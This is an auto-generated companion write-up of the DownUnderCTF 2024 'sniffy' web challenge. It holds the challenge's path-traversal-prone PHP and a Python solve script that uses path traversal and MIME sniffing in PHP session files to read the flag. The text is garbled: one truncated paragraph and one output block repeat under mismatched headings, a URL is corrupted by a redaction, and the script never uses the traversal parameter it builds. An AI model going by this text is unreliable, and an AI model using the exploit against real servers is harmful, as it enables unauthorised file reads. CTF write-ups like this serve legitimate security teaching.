# sniffy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ADFB7098DC1B1918`
> Repository: siunam321/CTF-Writeups
> Original path: DownUnderCTF-2024/web/sniffy/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/sniffy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** DownUnderCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 58 solves / 223 points Author: @hashkitten Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆ MIME sniffing in PHP session file

## Concept

Solved by: @siunam 58 solves / 223 points Author: @hashkitten Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆ MIME sniffing in PHP session file

## Objective

Reproduce the documented solution for sniffy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

curl, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can click on those play button to listen the sounds of kookaburras. If we clicked on one of those play button, it'll send a POST request to /audio.php with parameter f: Also, this web application allows us to switch to a different theme by clicking the top-right corner's button: When we clicked on that button, it'll send a GET request to / with parameter theme: Let's read this web application's source code and see what we can find! In this challenge, we can download a fil

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|18:11:54(HKT)]
└> file sniffy.zip
sniffy.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|18:11:56(HKT)]
└> unzip sniffy.zip
Archive:  sniffy.zip
  inflating: Dockerfile
  inflating: src/audio.php
   creating: src/audio/
  inflating: src/audio/k1.mp3
  inflating: src/audio/k2.mp3
  inflating: src/audio/k3.mp3
   creating: src/css/
  inflating: src/css/style-dark.css
  inflating: src/css/style-light.css
 extracting: src/flag.php
   creating: src/img/
  inflating: src/img/dark.svg
  inflating: src/img/light.svg
  inflating: src/img/play-dark.svg
  inflating: src/img/play-light.svg
  inflating: src/index.php
   creating: src/js/
  inflating: src/js/script.js
```

**Expected:** docker build --pull --rm -f "Dockerfile" -t sniffy:latest "."
[...]
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:08:37(HKT)]
└> docker run --rm -d -p 80:80/tcp sniffy:latest
[...]
...
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:17:54(HKT)]
└> curl -v http://localhost/
[...]
< HTTP/1.1 200 OK
[...]
< Set-Cookie: PHPSESSID=lgv40c5u0ctkfmp73rdmq1p6mi; path=/
[...]
...
root@c7ef7d0d2975:/var/www/html# cd /tmp
root@c7ef7d0d2975:/tmp# ls -lah
total 16K
drwxrwxrwt 1 root     root     4.0K Jul  9 11:19 .
drwxr-xr-x 1 root     root     4.0K Jul  9 11:09 ..
-rw------- 1 www-data www-data   37 Jul  9 11:19 sess_lgv40c5u0ctkfmp73rdmq1p6mi

### enumeration: Enumeration (command 2)

Index page: In here, we can click on those play button to listen the sounds of kookaburras. If we clicked on one of those play button, it'll send a POST request to /audio.php with parameter f: Also, this web application allows us to switch to a different theme by clicking the top-right corner's button: When we clicked on that button, it'll send a GET request to / with parameter theme: Let's read this web application's source code and see what we can find! In this challenge, we can download a fil

```php
<?php

define('FLAG', '<REDACTED_FLAG>');
```

**Expected:** docker build --pull --rm -f "Dockerfile" -t sniffy:latest "."
[...]
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:08:37(HKT)]
└> docker run --rm -d -p 80:80/tcp sniffy:latest
[...]
...
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:17:54(HKT)]
└> curl -v http://localhost/
[...]
< HTTP/1.1 200 OK
[...]
< Set-Cookie: PHPSESSID=lgv40c5u0ctkfmp73rdmq1p6mi; path=/
[...]
...
root@c7ef7d0d2975:/var/www/html# cd /tmp
root@c7ef7d0d2975:/tmp# ls -lah
total 16K
drwxrwxrwt 1 root     root     4.0K Jul  9 11:19 .
drwxr-xr-x 1 root     root     4.0K Jul  9 11:09 ..
-rw------- 1 www-data www-data   37 Jul  9 11:19 sess_lgv40c5u0ctkfmp73rdmq1p6mi

### enumeration: Enumeration (command 3)

Index page: In here, we can click on those play button to listen the sounds of kookaburras. If we clicked on one of those play button, it'll send a POST request to /audio.php with parameter f: Also, this web application allows us to switch to a different theme by clicking the top-right corner's button: When we clicked on that button, it'll send a GET request to / with parameter theme: Let's read this web application's source code and see what we can find! In this challenge, we can download a fil

```php
<?php

$file = 'audio/' . $_GET['f'];

if (!file_exists($file)) {
    http_response_code(404); die;
}

$mime = mime_content_type($file);

if (!$mime || !str_starts_with($mime, 'audio')) {
    http_response_code(403); die;
}

header("Content-Type: $mime");
readfile($file);
```

**Expected:** docker build --pull --rm -f "Dockerfile" -t sniffy:latest "."
[...]
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:08:37(HKT)]
└> docker run --rm -d -p 80:80/tcp sniffy:latest
[...]
...
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|19:17:54(HKT)]
└> curl -v http://localhost/
[...]
< HTTP/1.1 200 OK
[...]
< Set-Cookie: PHPSESSID=lgv40c5u0ctkfmp73rdmq1p6mi; path=/
[...]
...
root@c7ef7d0d2975:/var/www/html# cd /tmp
root@c7ef7d0d2975:/tmp# ls -lah
total 16K
drwxrwxrwt 1 root     root     4.0K Jul  9 11:19 .
drwxr-xr-x 1 root     root     4.0K Jul  9 11:09 ..
-rw------- 1 www-data www-data   37 Jul  9 11:19 sess_lgv40c5u0ctkfmp73rdmq1p6mi

### exploitation: Exploitation

Armed with above information, our exploitation steps are: 1. Append the audio/x-screamtracker-module magic number M.K. at byte number 1080 via GET route / with theme parameter 2. Path traversal to read our session file at /tmp/sess_ via GET route /audio.php with f parameter Let's write a solve script to get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re
from threading import Thread

PHP_SESSION_NAME = 'PHPSESSID'
PHP_SESSION_FILE_LOCATION = '/tmp/sess_'
MAGIC_BYTE_NUMBER = 1080
MAGIC_NUMBER = 'M.K.'
PATH_TRAVERSAL = '../../../../../../../'
FLAG_REGEX = re.compile('(DUCTF\{.*?\})')

def appendMagicNumber(baseUrl, offset):
    sessionFilePrefixLength = len('flag|s:7:"<REDACTED_FLAG>";theme|s:1337:"";')
    appendedSessionFileContent = 'A' * (MAGIC_BYTE_NUMBER - sessionFilePrefixLength - offset) 
    appendedSessionFileContent += MAGIC_NUMBER

    themeParameter = f'?theme={appendedSessionFileContent}'
    url = f'{baseUrl}{themeParameter}'
    sessionCookie = requests.get(url).cookies.get(PHP_SESSION_NAME)
    return sessionCookie

def getFlag(baseUrl, sessionCookie, offset):
    fileParameter = f'?f={PATH_TRAVERSAL}{PHP_SESSION_FILE_LOCATION}{sessionCookie}'
    audioUrl = f'{baseUrl}/audio.<REDACTED_FLAG>'
    response = requests.get(audioUrl)
    if response.status_code == 403:
        # print('[-] Our session file MIME type did not starts with "audio"')
        return
    elif response.status_code == 404:
        # print('[-] The session file doesn\'t exist')
        return
    
    flag = re.search(FLAG_REGEX, response.text).group(1)
    print(f'\n[+] We successfully tricked the PHP function MIME type to start with "audio" at offset {offset}!')
    print(f'[+] Here\'s the flag: {flag}')
    exit(0)

def exploit(baseUrl, offset):
    print(f'[*] Trying offset {offset}', end='\r')
    sessionCookie = appendMagicNumber(baseUrl, offset)
    getFlag(baseUrl, sessionCookie, offset)

if __name__ == '__main__':
    # baseUrl = 'http://localhost'
    baseUrl = 'https://web-sniffy-d9920bbcf9df.2024.ductf.dev'

    for offset in range(-50, 50):
        thread = Thread(target=exploit, args=(baseUrl, offset))
        thread.start()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/sniffy)-[2024.07.09|20:46:51(HKT)]
└> python3 solve.py
[*] Trying offset 404
[+] We successfully tricked the PHP function MIME type to start with "audio" at offset 44!
[+] Here's the flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `DownUnderCTF-2024/web/sniffy/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/sniffy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
